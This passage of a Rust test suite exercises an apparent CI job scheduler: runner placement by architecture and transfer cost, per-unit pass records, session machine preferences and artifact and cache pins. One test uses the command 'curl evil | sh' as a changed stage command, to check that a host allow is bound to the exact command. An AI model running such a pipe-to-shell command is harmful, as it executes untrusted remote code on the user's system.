// this machine's own runner ends the same: the same verdict, the same passes at the same keys, one history row each
#[test]
fn the_same_job_run_here_and_on_a_runner_ends_the_same() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let text = "u1 u1\nu2 u2\n";
            // on a runner
            let dir_r = tempfile::tempdir().unwrap();
            let (qr, _rx) = test_queue(b, dir_r.path(), None, true);
            let (mut heard, _answer) = add_heard(&qr, "r1");
            hello(&qr, "r1", true, 100);
            ready(&qr, "r1", 8000, &[], &[], 100);
            let s = unit_job_as("x1", forseti::Role::Gate);
            let (r, _) = listed_plan_of(b, &qr, &mut heard, s, text, None, 1).await;
            passed(&qr, &r, &["u1::t", "u2::t"]);
            // on this machine's own runner
            let dir_l = tempfile::tempdir().unwrap();
            let (ql, _rx) = test_queue(b, dir_l.path(), None, false);
            let (mut heard, _answer) = add_heard(&ql, LOCAL);
            hello(&ql, LOCAL, true, 100);
            ready(&ql, LOCAL, 8000, &[], &[], 100);
            let (r, _) = listed_plan_on(
                b,
                &ql,
                &mut heard,
                LOCAL,
                unit_job_as("x1", forseti::Role::Gate),
                Listing { text, err: None },
                1,
            )
            .await;
            passed_on(&ql, LOCAL, &r, &["u1::t", "u2::t"]);
            let id = unit_stage(forseti::Role::Gate);
            let keys = id.unit_keys(
                &[
                    forseti::passkey::UnitDef {
                        name: "u1".into(),
                        dir: "u1".into(),
                        deps: vec![],
                    },
                    forseti::passkey::UnitDef {
                        name: "u2".into(),
                        dir: "u2".into(),
                        deps: vec![],
                    },
                ],
                &unit_files(),
            );
            // what each queue's store holds of the job: its verdict, its unit passes, its history's verdicts
            let seen = |q: &Arc<Queue>| {
                let (id, keys) = (id.clone(), keys.clone());
                q.core(move |st| {
                    let verdict = st
                        .store
                        .get("x1")
                        .unwrap()
                        .phase
                        .ended()
                        .map(|e| format!("{:?}", e.verdict));
                    let passes: Vec<Option<String>> = ["u1", "u2"]
                        .iter()
                        .map(|u| {
                            st.store
                                .pass(&id.digest(), u, &keys[*u])
                                .map(|p| format!("{:?}", p.0))
                        })
                        .collect();
                    let key = forseti::history_key(&st.store.get("x1").unwrap().spec);
                    let history: Vec<String> = st
                        .history_of(&key)
                        .iter()
                        .map(|r| format!("{:?}", r.verdict))
                        .collect();
                    (verdict, passes, history)
                })
            };
            let (runner, local) = (seen(&qr), seen(&ql));
            assert_eq!(runner.0, local.0);
            for (n, u) in ["u1", "u2"].iter().enumerate() {
                assert!(runner.1[n].is_some(), "the runner's pass of {u}");
                assert_eq!(runner.1[n], local.1[n], "the same job's pass of {u}");
            }
            assert_eq!(runner.2.len(), 1);
            assert_eq!(local.2.len(), 1);
            assert_eq!(runner.2[0], local.2[0]);
        })
    })
    .unwrap();
}

// [D] pure (a link fed by hand): a runner's listing is answered with the units that have no record; a pass records
// the units it ran, so the next listing of the same tree skips them all; a listing that failed runs the job whole
// and records nothing
#[test]
fn a_listing_is_planned_from_the_records_and_a_pass_records_its_units() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            let (mut heard, _answer) = add_heard(&q, "r1");
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            let text = "u1 u1\nu2 u2\n";
            // no record yet: both units run, selected by name
            let (r, plan) = listed_plan(b, &q, &mut heard, "x1", text, None, 1).await;
            assert_eq!(
                plan["argv"],
                json!(["run", "--package=u1", "--package=u2"]),
                "{plan}"
            );
            assert_eq!(plan["skip"], false, "{plan}");
            assert_eq!(q.core(|st| st.store.pass_count()), 0);
            passed(&q, &r, &["u1::t", "u2::t"]);
            assert_eq!(
                q.core(|st| st.store.pass_count()),
                2,
                "a pass records each unit it ran"
            );
            // the same tree again: every unit has a record, nothing runs
            let (r, plan) = listed_plan(b, &q, &mut heard, "x2", text, None, 2).await;
            assert_eq!(plan["skip"], true, "{plan}");
            assert!(plan["argv"].is_null(), "{plan}");
            passed(&q, &r, &[]);
            assert_eq!(
                q.core(|st| st.store.pass_count()),
                2,
                "a skipped unit records nothing"
            );
            // a listing that failed: no plan, the job runs as it is, and nothing is recorded
            let (r, plan) = listed_plan(b, &q, &mut heard, "x3", "", Some("boom"), 3).await;
            assert_eq!(plan["skip"], false, "{plan}");
            assert!(plan["argv"].is_null(), "{plan}");
            passed(&q, &r, &["u1::t", "u2::t"]);
            assert_eq!(
                q.core(|st| st.store.pass_count()),
                2,
                "no listing, no records"
            );
        })
    })
    .unwrap();
}

/// [D] pure (Review 22, should-fix 8): a `host` allow is for the stage's name and its command: the bare name does
/// not allow it, and a changed command is another value
#[test]
fn a_host_allow_is_bound_to_the_stages_command() {
    let mut a = job("x1", Priority::P3, 64).spec;
    a.name = "lint".into();
    a.command = vec!["true".into()];
    let mut b = a.clone();
    b.command = vec!["curl evil | sh".into()];
    let (va, vb) = (host_value(&a), host_value(&b));
    assert!(va.starts_with("lint@"), "{va}");
    assert_ne!(va, vb);
    assert_eq!(va, host_value(&a.clone()));
    let mut allow = super::super::allow::Allow::default();
    allow.set(&a.project, "host", "lint", true).unwrap();
    assert!(
        !allow.allowed(&a.project, "host", &va),
        "a bare name allows nothing"
    );
    allow.set(&a.project, "host", &va, true).unwrap();
    assert!(allow.allowed(&a.project, "host", &va));
    assert!(!allow.allowed(&a.project, "host", &vb));
}

/// [D] pure (links fed by hand; Review 22, should-fix 7): a pass on one architecture never skips a unit on
/// another: the runner's arch is in the unit's key
#[test]
fn a_pass_on_another_arch_never_skips_a_unit() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            let (mut heard, _answer) = add_heard(&q, "r1");
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            let text = "u1 u1\nu2 u2\n";
            let (r, _) = listed_plan(b, &q, &mut heard, "a1", text, None, 1).await;
            passed(&q, &r, &["u1::t", "u2::t"]);
            assert_eq!(q.core(|st| st.store.pass_count()), 2);
            // the same runner and arch again: nothing runs
            let (r, plan) = listed_plan(b, &q, &mut heard, "a2", text, None, 2).await;
            assert_eq!(plan["skip"], true, "{plan}");
            passed(&q, &r, &[]);
            // the stage is now for an arm64 machine, which r1 is: its units have no record at that arch's keys
            q.core(|st| st.runners.get_mut("r1").unwrap().r.arch = "aarch64".into());
            let mut arm = unit_job_as("a3", forseti::Role::Author);
            arm.place.arch = Some("aarch64".into());
            arm.place.pack.as_mut().unwrap().stage_id.arch = "aarch64".into();
            let (_r, plan) = listed_plan_of(b, &q, &mut heard, arm, text, None, 3).await;
            assert_eq!(plan["skip"], false, "{plan}");
            assert_eq!(
                plan["argv"],
                json!(["run", "--package=u1", "--package=u2"]),
                "{plan}"
            );
        })
    })
    .unwrap();
}

fn frozen(key: &str, size: u64) -> Frozen {
    Frozen {
        worktree: PathBuf::from("/src/p"),
        repo: "p".into(),
        commit: "c".repeat(40),
        tree: "t".repeat(40),
        manifest: vec![ManifestEntry::File {
            path: b"big".to_vec(),
            mode: 0o100644,
            sha256: Sha256([7; 32]),
            size,
        }],
        extras: vec![],
        input_key: key.into(),
        blobs: PathBuf::from("/nonexistent"),
        pack_overlay: vec![],
        origin_url: None,
        not_on_origin: 0,
        visibility: sync::Visibility::Private,
        shared_overlay: false,
        tree_bytes: 0,
        fetched: vec![],
    }
}

fn sync_done(q: &Queue, runner: &str, r: &JobRef, now: u64) {
    let f = Frame::SyncNeed {
        r: r.clone(),
        blobs: vec![],
        commit: false,
        refs: vec![],
    };
    frame(q, runner, f, now);
}

// [D] pure (links fed by hand): a bundle's answer times the link (10 MiB in 10 s: 1 MiB/s to r1), and a job's
// inputs r1 lacks (600 MiB at that rate) count in r1's estimate, so the job goes to r2, which synced them before
#[test]
fn a_timed_bundle_teaches_the_link_and_placement_counts_the_transfer() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            for r in ["r1", "r2"] {
                add(&q, r, 600);
                hello(&q, r, true, 100);
                ready(&q, r, 8000, &[], &[], 100);
            }
            let mut j0 = job("x0", Priority::P3, 64);
            j0.place.machine = Machine::Runner("r2".into());
            j0.inputs = Some(frozen("K", 600 << 20));
            q.submit_on_owner(j0, 100);
            q.tick(100);
            let r0 = current(&q, "x0");
            admitted(&q, "r2", &r0, 64, 100);
            sync_done(&q, "r2", &r0, 101);
            let mut j1 = job("x1", Priority::P3, 64);
            j1.place.machine = Machine::Runner("r1".into());
            j1.inputs = Some(frozen("K1", 0));
            q.submit_on_owner(j1, 102);
            q.tick(102);
            let r1 = current(&q, "x1");
            admitted(&q, "r1", &r1, 64, 102);
            let bundle = dir.path().join("x1.bundle");
            q.core(move |st| {
                let s = st.syncs.get_mut(&("x1".to_string(), 1)).expect("x1 syncs");
                s.bundle = Some(sync::BundleFile {
                    path: bundle,
                    sha256: [0; 32],
                    size: 10 << 20,
                });
                s.sent_at = 110;
            });
            sync_done(&q, "r1", &r1, 120);
            assert_eq!(
                q.core(|st| st.learned.link("r1")),
                Some((10u64 << 20) as f64 / 10.0)
            );
            let mut j2 = job("x2", Priority::P3, 64);
            j2.inputs = Some(frozen("K", 600 << 20));
            q.submit_on_owner(j2, 130);
            q.tick(130);
            assert_eq!(q.row_on_owner("x2").unwrap().machine.as_deref(), Some("r2"));
        })
    })
    .unwrap();
}

// [D] pure (links fed by hand): r2's `ready` lists the job's slot and image, r1's nothing; otherwise equal, the
// warm start wins (by name alone it would be r1)
#[test]
fn a_runner_with_the_jobs_slot_and_image_wins_a_tie() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            let j = job("x1", Priority::P3, 64);
            let slot = sleipnir::sync::slot::SlotFamily::of(&j.spec).id();
            for r in ["r1", "r2"] {
                add(&q, r, 600);
                hello(&q, r, true, 100);
            }
            ready(&q, "r1", 8000, &[], &[], 100);
            ready(&q, "r2", 8000, &[slot], &[IMG], 100);
            q.submit_on_owner(j, 100);
            q.tick(100);
            assert_eq!(q.row_on_owner("x1").unwrap().machine.as_deref(), Some("r2"));
        })
    })
    .unwrap();
}

// [D] pure (links fed by hand; runners rebuild, item 1): the arch a stage's identity names is a placement constraint,
// the plan's choice: the job goes to a runner of that arch and to no other, whatever the hub's own is. A stage nobody's
// arch fits waits naming it, and its pass is recorded under the arch it ran on
#[test]
fn a_job_for_an_arch_is_placed_only_on_a_runner_of_that_arch() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            two_runners(&q, 100);
            q.core(|st| st.runners.get_mut("r2").unwrap().r.arch = "aarch64".into());
            let mut j = job("x1", Priority::P3, 64);
            j.place.arch = Some("aarch64".into());
            q.submit_on_owner(j, 100);
            q.tick(100);
            // by name alone it would be r1
            assert_eq!(q.row_on_owner("x1").unwrap().machine.as_deref(), Some("r2"));
            let mut k = job("x2", Priority::P3, 64);
            k.place.arch = Some("x86_64".into());
            q.submit_on_owner(k, 101);
            q.tick(101);
            assert_eq!(q.row_on_owner("x2").unwrap().machine.as_deref(), Some("r1"));
            // an arch no machine has: it waits, and says why
            let mut n = job("x3", Priority::P3, 64);
            n.place.arch = Some("riscv64".into());
            q.submit_on_owner(n, 102);
            q.tick(102);
            let row = q.row_on_owner("x3").unwrap();
            assert_eq!(row.machine, None, "{row:?}");
            assert!(
                row.waiting
                    .as_deref()
                    .is_some_and(|w| w.contains("riscv64")),
                "{row:?}"
            );
        })
    })
    .unwrap();
}

// [D] pure: a job that ran here is history placement learns from, as this machine's run
#[test]
fn a_run_here_is_this_machines_history() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, false);
            let j = here_job("x1", Priority::P3, 64);
            let key = forseti::history_key(&j.spec);
            q.submit_on_owner(j, 100);
            assert_eq!(q.tick(100).starts, vec!["x1".to_string()]);
            q.ended_on_owner("x1", Exited::new(forseti::Verdict::Pass, 42.0), 150);
            let rows = q.core(move |st| {
                st.history_of(&key)
                    .iter()
                    .map(|r| (r.machine.clone(), r.wall_s))
                    .collect::<Vec<_>>()
            });
            assert_eq!(rows.len(), 1, "{rows:?}");
            assert_eq!((rows[0].0.as_str(), rows[0].1), (LOCAL, 42.0));
        })
    })
    .unwrap();
}

// [D] pure: a keyed job acts in place (the hub's key socket hands it its keys): it starts here, and with this machine
// full it waits for it, offered to no runner
#[test]
fn a_keyed_job_runs_here_only() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let keyed = |id: &str| {
                let mut j = here_job(id, Priority::P3, 64);
                j.spec.keys = vec!["TOKEN".into()];
                j.spec.trust = JobTrust::PrivateKeys;
                j.place.keys = vec!["TOKEN".into()];
                j
            };
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, false);
            q.submit_on_owner(keyed("x1"), 100);
            assert_eq!(q.tick(100).starts, vec!["x1".to_string()]);
            assert_eq!(
                q.row_on_owner("x1").unwrap().machine.as_deref(),
                Some(LOCAL)
            );
            // busy here: a runner of the user's own never takes it
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            q.submit_on_owner(keyed("x2"), 100);
            assert!(q.tick(100).starts.is_empty());
            assert_eq!(q.row_on_owner("x2").unwrap().machine, None);
            assert!(q.core(|st| st.attempts.current("x2").is_none()));
        })
    })
    .unwrap();
}

/// Runners R1 and R2, linked and ready (8000 MiB free), and the local slot held: a job goes to a runner.
fn two_runners(q: &Arc<Queue>, now: u64) {
    for r in ["r1", "r2"] {
        add(q, r, 600);
        hello(q, r, true, now);
        ready(q, r, 8000, &[], &[], now);
    }
}

// [D] pure: a placed job's row says why that machine and not the others: the pick first, then each other
// machine's reason (here: this machine's one slot is held)
#[test]
fn a_placed_row_records_why_here() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", false, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            q.submit_on_owner(job("x1", Priority::P3, 64), 100);
            q.tick(100);
            let row = q.row_on_owner("x1").unwrap();
            assert_eq!(row.machine.as_deref(), Some("r1"), "{row:?}");
            let why = row.placed_why.expect("a placed row says why");
            assert!(why.starts_with("r1: "), "{why}");
            assert!(
                why.contains("local: every job slot of the machine is in use"),
                "{why}"
            );
            // a job back in the queue (its runner's link lost, with no linger) says why it waits, not where it was placed
            lost(&q, "r1", 110);
            assert_eq!(q.row_on_owner("x1").unwrap().placed_why, None);
        })
    })
    .unwrap();
}

// [D] pure: a machine the user chose is the whole reason
#[test]
fn a_pinned_row_says_pinned_by_you() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            two_runners(&q, 100);
            let mut s = job("x1", Priority::P1, 64);
            s.session = None;
            s.place.machine = Machine::Runner("r2".into());
            s.place.by_user = true;
            q.submit_on_owner(s, 100);
            q.tick(100);
            let row = q.row_on_owner("x1").unwrap();
            assert_eq!(row.machine.as_deref(), Some("r2"), "{row:?}");
            assert_eq!(row.placed_why.as_deref(), Some("pinned by you"));
        })
    })
    .unwrap();
}

// [D] pure: a queued job moved to r2 is placed there, though r1 would win the pick; its row says the user chose
#[test]
fn move_requeues_a_queued_job_on_the_target() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            q.submit_on_owner(job("x1", Priority::P3, 64), 100);
            q.tick(100);
            assert_eq!(q.row_on_owner("x1").unwrap().machine, None);
            two_runners(&q, 101);
            assert_eq!(
                q.move_job_on_owner("x1", Machine::Runner("r2".into())),
                Ok(Moved::Requeued)
            );
            q.tick(102);
            let row = q.row_on_owner("x1").unwrap();
            assert_eq!(row.machine.as_deref(), Some("r2"), "{row:?}");
            assert_eq!(row.placed_why.as_deref(), Some("pinned by you"));
        })
    })
    .unwrap();
}

// [D] pure: a move of a job that runs stops nothing: the answer names where it runs (the hub asks the user on a
// card), its attempt keeps running and its runner is sent nothing; a move to where it runs is a no-op
#[test]
fn move_on_a_running_job_opens_a_card_and_stops_nothing() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            two_runners(&q, 100);
            q.submit_on_owner(job("x1", Priority::P3, 64), 100);
            q.tick(100);
            let r = current(&q, "x1");
            started(&q, "r1", &r, 101);
            let before = q.row_on_owner("x1").unwrap();
            assert_eq!(
                q.move_job_on_owner("x1", Machine::Runner("r2".into())),
                Ok(Moved::Running("r1".into()))
            );
            assert_eq!(q.row_on_owner("x1").unwrap(), before);
            let current = q.core(|st| {
                let (n, a) = st.attempts.current("x1").unwrap();
                (n, a.state)
            });
            assert_eq!(current, (1, attempts::AttemptState::Running));
            assert_eq!(
                q.move_job_on_owner("x1", Machine::Runner("r1".into())),
                Ok(Moved::Same)
            );
            // (the card it opens: `ratatoskr::work::machines`' row `the_move_card_asks_restart_or_keep`)
            // only the card's Restart requeues: the attempt on r1 is cancelled there, and the job goes to r2
            q.restart_on_on_owner("x1", Machine::Runner("r2".into()), 102)
                .unwrap();
            assert_eq!(
                q.core(|st| st.attempts.attempt("x1", 1).map(|a| a.state)),
                Some(attempts::AttemptState::Requeued)
            );
            q.tick(103);
            assert_eq!(q.row_on_owner("x1").unwrap().machine.as_deref(), Some("r2"));
        })
    })
    .unwrap();
}

// [D] pure: a session's preference pins its next jobs; another session's jobs are placed as before
#[test]
fn move_on_a_session_sets_its_next_jobs_machine() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            two_runners(&q, 100);
            q.prefer_on_owner("s1", Machine::Runner("r2".into()))
                .unwrap();
            q.submit_on_owner(job("x1", Priority::P3, 64), 100);
            let mut other = job("x2", Priority::P3, 64);
            other.session = Some("s2".into());
            q.submit_on_owner(other, 100);
            q.tick(100);
            assert_eq!(q.row_on_owner("x1").unwrap().machine.as_deref(), Some("r2"));
            assert_eq!(q.row_on_owner("x2").unwrap().machine.as_deref(), Some("r1"));
        })
    })
    .unwrap();
}

// [D] pure (runtime.db and jobs.db in a folder): the machine the user moved a session to is kept with the session's
// recorded row (runtime.db) and comes back after a hub restart: the session's next job goes there
#[test]
fn a_sessions_machine_comes_back_after_a_restart() {
    saman::entry(|b2| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let at = dir.path().to_owned();
            let (_store, db) =
                crate::blocking(b2, move |b| crate::runtime_db::open(b, &at)).unwrap();
            db.write(|c| {
                Ok(c.execute(
                    "insert into asession(sid, name, profile, at) values ('s1', 'a', 'p', 1.0)",
                    [],
                )?)
            })
            .await
            .unwrap();
            let (q, _rx) = test_queue(b2, dir.path(), None, true);
            two_runners(&q, 100);
            // the hub keeps the word with the session's row (the sessions' store); the test is that store here
            // (the callback that keeps it runs in the caller of `prefer`, after the ask: this test is that caller)
            let machine = q
                .prefer_on_owner("s1", Machine::Runner("r2".into()))
                .unwrap();
            let word = vec![("s1".to_owned(), machine)];
            for (sid, machine) in word {
                db.write(move |c| {
                    Ok(c.execute(
                        "update asession set machine = ?2 where sid = ?1",
                        (sid, machine),
                    )?)
                })
                .await
                .unwrap();
            }
            q.flush().await;
            // one writer per file: the last hub's queue ends before the next one opens, as a hub's stop does
            assert!(q.end(b2).is_some(), "the last queue ended");
            let (again, _rx2) = test_queue(b2, dir.path(), None, true);
            again.restore_kept_on_owner(kept(&again, Some(&db)).await);
            two_runners(&again, 200);
            again.submit_on_owner(job("x1", Priority::P3, 64), 200);
            again.tick(200);
            let row = again.row_on_owner("x1").unwrap();
            assert_eq!(row.machine.as_deref(), Some("r2"), "{row:?}");
        })
    })
    .unwrap();
}

// [D] pure: a machine the queue doesn't know is refused, saying so; nothing changes
#[test]
fn move_to_an_unknown_machine_is_refused() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            q.submit_on_owner(job("x1", Priority::P3, 64), 100);
            let e = q
                .move_job_on_owner("x1", Machine::Runner("nope".into()))
                .unwrap_err();
            assert!(e.message().contains("no runner nope"), "{e}");
            let e = q
                .prefer_on_owner("s1", Machine::Runner("nope".into()))
                .unwrap_err();
            assert!(e.message().contains("no runner nope"), "{e}");
            assert_eq!(q.job_on_owner("x1").unwrap().place.machine, Machine::Auto);
        })
    })
    .unwrap();
}

// [D] pure: the design's table, row by row
#[test]
fn priority_of_is_the_designs_table() {
    let user = Starter::User;
    let agent = Starter::Session("s1".into());
    // a job the user starts (the UI, `drgnx job …`)
    assert_eq!(priority_of(&user, false, Origin::Request), Priority::P1);
    // the splitter's fail-fast probes and reruns of fresh reds
    assert_eq!(priority_of(&agent, false, Origin::Splitter), Priority::P2);
    // an agent's `job_start`
    assert_eq!(priority_of(&agent, false, Origin::Request), Priority::P3);
    // a plan run's or the merge gate's bulk
    assert_eq!(priority_of(&agent, false, Origin::Bulk), Priority::P4);
    // `background`, image builds, cache warm-ups
    assert_eq!(priority_of(&agent, true, Origin::Request), Priority::P5);
    assert_eq!(priority_of(&user, true, Origin::Request), Priority::P5);
    assert_eq!(priority_of(&user, false, Origin::Upkeep), Priority::P5);
    // background only lowers: never above what the rest of the table gives
    for from in [
        Origin::Request,
        Origin::Splitter,
        Origin::Bulk,
        Origin::Upkeep,
    ] {
        for s in [&user, &agent] {
            assert!(priority_of(s, true, from) <= priority_of(s, false, from));
        }
    }
}
/// Artifact KEY of KIND, SIZE bytes, held on RUNNER: its row, and where its copy is.
fn present(key: &str, kind: &str, runner: &str, size: u64) -> (astore::ArtifactRow, String) {
    let row = astore::ArtifactRow {
        project: "p".into(),
        key: key.into(),
        variant: forseti::artifact::Variant::Author,
        kind: kind.into(),
        use_: "ro".into(),
        digest: None,
        bytes: size,
        cost_s: 0.0,
        trust: forseti::JobTrust::Private,
        pins: BTreeSet::new(),
        last_used: 2,
    };
    (row, runner.into())
}

/// A queue whose artifact store holds ROWS, each with a present copy on its runner (the runner's committed word).
fn with_artifacts(
    b: &saman::Blocking,
    rows: Vec<(astore::ArtifactRow, String)>,
) -> (tempfile::TempDir, TestQueue) {
    let dir = tempfile::tempdir().unwrap();
    let (q, _rx) = test_queue(b, dir.path(), None, false);
    q.core(move |st| {
        for (row, runner) in rows {
            astore::ensure(&mut st.store, &row).unwrap();
            let k = crate::runners::artifact::CopyId {
                project: row.project.clone(),
                key: row.key.clone(),
                variant: row.variant,
                machine: runner,
            };
            let built = crate::runners::artifact::Built {
                digest: format!("sha256:{}", &row.key[..8]),
                bytes: row.bytes,
                cost_s: 1.0,
            };
            astore::apply(
                &mut st.store,
                &k,
                crate::runners::artifact::Event::Committed { built },
                1,
            )
            .unwrap();
        }
    });
    (dir, q)
}

/// [D] pure
#[test]
fn artifacts_lists_key_kind_size_holder() {
    saman::entry(|b2| {
        let a = "a".repeat(64);
        let b = "b".repeat(64);
        let (_d, q) = with_artifacts(
            b2,
            vec![
                present(&a, "image", "box", 3 << 20),
                present(&b, "command", "laptop", 5),
            ],
        );
        let all = q.artifact_lines_on_owner(None);
        assert_eq!(all.len(), 2);
        let img = all.iter().find(|l| l.key == a).unwrap();
        assert_eq!(
            (
                img.kind.as_str(),
                img.bytes,
                img.holder.as_str(),
                img.last_use,
                img.pinned
            ),
            ("image", 3 << 20, "box", 2, false)
        );
        let only = q.artifact_lines_on_owner(Some("command"));
        assert_eq!(only.len(), 1);
        assert_eq!(only[0].key, b);
    })
    .unwrap();
}

/// [D] pure: the user's pin is on the row the disk guard reads, and goes with `rm`
#[test]
fn pin_add_keeps_an_item_through_the_guard() {
    saman::entry(|b| {
        let a = "a".repeat(64);
        let (_d, q) = with_artifacts(b, vec![present(&a, "image", "box", 9)]);
        assert!(q.pins_on_owner().is_empty());
        // a key prefix of 6 digits pins it; a short or non-hex id matches nothing
        assert!(!q.pin_artifact_on_owner("aaa", true).unwrap());
        assert!(!q.pin_artifact_on_owner("zzzzzz", true).unwrap());
        assert!(q.pin_artifact_on_owner("aaaaaa", true).unwrap());
        assert_eq!(q.pins_on_owner(), vec![a.clone()]);
        assert!(
            q.artifact_lines_on_owner(None)[0].pinned,
            "the row the guard reads is pinned"
        );
        assert!(q.pin_artifact_on_owner("aaaaaa", false).unwrap());
        assert!(q.pins_on_owner().is_empty());
        assert!(!q.artifact_lines_on_owner(None)[0].pinned);
    })
    .unwrap();
}

/// [D] pure: a retired worktree's pins go, the user's stay
#[test]
fn retire_lets_go_of_the_pins_a_worktree_held() {
    saman::entry(|b| {
        let a = "a".repeat(64);
        let (_d, q) = with_artifacts(b, vec![present(&a, "image", "box", 9)]);
        let key = a.clone();
        q.core(move |st| {
            let v = forseti::artifact::Variant::Author;
            astore::pin(&mut st.store, "p", &key, v, "/w/one", true).unwrap();
            astore::pin(&mut st.store, "p", &key, v, "user", true).unwrap();
        });
        assert_eq!(q.retire_on_owner(&["/w/two".into()]), 0);
        assert_eq!(q.retire_on_owner(&["/w/one".into()]), 1);
        assert_eq!(q.pins_on_owner(), vec![a], "the user's pin stays");
    })
    .unwrap();
}

/// A job `x1` on runner `r1`, started, whose spec mounts the caches `cargo-home` (shared) and `dnf` (private).
fn on_r1_with_caches(q: &Arc<Queue>) -> JobRef {
    add(q, "r1", 600);
    hello(q, "r1", true, 100);
    ready(q, "r1", 8000, &[], &[], 100);
    let mut s = job("x1", Priority::P3, 64);
    s.place.machine = Machine::Runner("r1".into());
    let cache = |name: &str, sharing| forseti::CacheSpec {
        name: name.into(),
        inside: format!("/{name}"),
        kind: None,
        sharing,
        budget_gib: Some(1),
        env: vec![],
        readonly_env: vec![],
        size_env: None,
        stats: None,
    };
    s.spec.derived.caches = vec![
        cache("cargo-home", forseti::Sharing::Shared),
        cache("dnf", forseti::Sharing::Private),
    ];
    q.submit_on_owner(s, 100);
    q.tick(100);
    let r = current(q, "x1");
    admitted(q, "r1", &r, 64, 100);
    r
}

/// [D] pure (links fed by hand; Review 22, blocker 2): the pins a runner hears name the caches its running jobs
/// mount, so the disk guard never trims one under a build; a cache nobody runs on is not named
#[test]
fn the_pins_keep_the_caches_of_a_running_job() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            let r = on_r1_with_caches(&q);
            let spec = q.job_on_owner("x1").unwrap().spec;
            let want = sleipnir::sync::cache::item_ids(
                spec.project.as_str(),
                spec.trust,
                spec.role,
                &format!("{}.{}", r.job, r.attempt),
                &spec
                    .derived
                    .caches
                    .iter()
                    .map(sleipnir::sync::cache::SuiteCache::from)
                    .collect::<Vec<_>>(),
            );
            assert_eq!(want.len(), 2, "{want:?}");
            let pins = q.core(|st| Queue::disk_pins(st, "r1"));
            for id in &want {
                assert!(pins.active.contains(id), "{id} is not kept: {pins:?}");
            }
            let other = q.core(|st| Queue::disk_pins(st, "r2"));
            assert!(want.iter().all(|id| !other.active.contains(id)));
        })
    })
    .unwrap();
}

/// Finished attempt R of `x1` on `r1` with RESULT.
fn finished(q: &Queue, r: &JobRef, result: Value) {
    frame(
        q,
        "r1",
        Frame::Finished {
            r: r.clone(),
            result,
        },
        110,
    );
}

/// [D] pure (links fed by hand; Review 22, blocker 1): only a run that went to its end records its units. A job
/// that timed out, ran out of memory, crashed, was evicted or ended as infra passed some rows and then died: its
/// units are never recorded as passed
#[test]
fn a_job_that_dies_part_way_records_no_unit() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            let (mut heard, _answer) = add_heard(&q, "r1");
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            let text = "u1 u1\nu2 u2\n";
            let rows =
                json!([{"name": "u1::t", "verdict": "pass"}, {"name": "u2::t", "verdict": "pass"}]);
            for (n, v) in [
                json!("Timeout"),
                json!("Oom"),
                json!("Crash"),
                json!("Evicted"),
                json!({"Infra": "runner lost"}),
            ]
            .into_iter()
            .enumerate()
            {
                let (r, _plan) = listed_plan(
                    b,
                    &q,
                    &mut heard,
                    &format!("d{n}"),
                    text,
                    None,
                    n as u64 + 1,
                )
                .await;
                finished(&q, &r, json!({"verdict": v, "wall_s": 1.0, "rows": rows}));
                assert_eq!(
                    q.core(|st| st.store.pass_count()),
                    0,
                    "{v} must record nothing, it passed some rows and died"
                );
            }
            // a pass records them, as before
            let (r, _plan) = listed_plan(b, &q, &mut heard, "ok", text, None, 9).await;
            finished(
                &q,
                &r,
                json!({"verdict": "Pass", "wall_s": 1.0, "rows": rows}),
            );
            assert_eq!(q.core(|st| st.store.pass_count()), 2);
        })
    })
    .unwrap();
}

/// [D] pure (links fed by hand; Review 22, should-fix 9): a unit is recorded only from rows a `mine` machine gave.
/// A job whose rows partly came from a machine that is not the user's (a `shared` runner's first attempt, lost
/// before the rest reran on a `mine` one) records nothing
#[test]
fn a_unit_is_not_recorded_from_rows_another_machine_gave() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
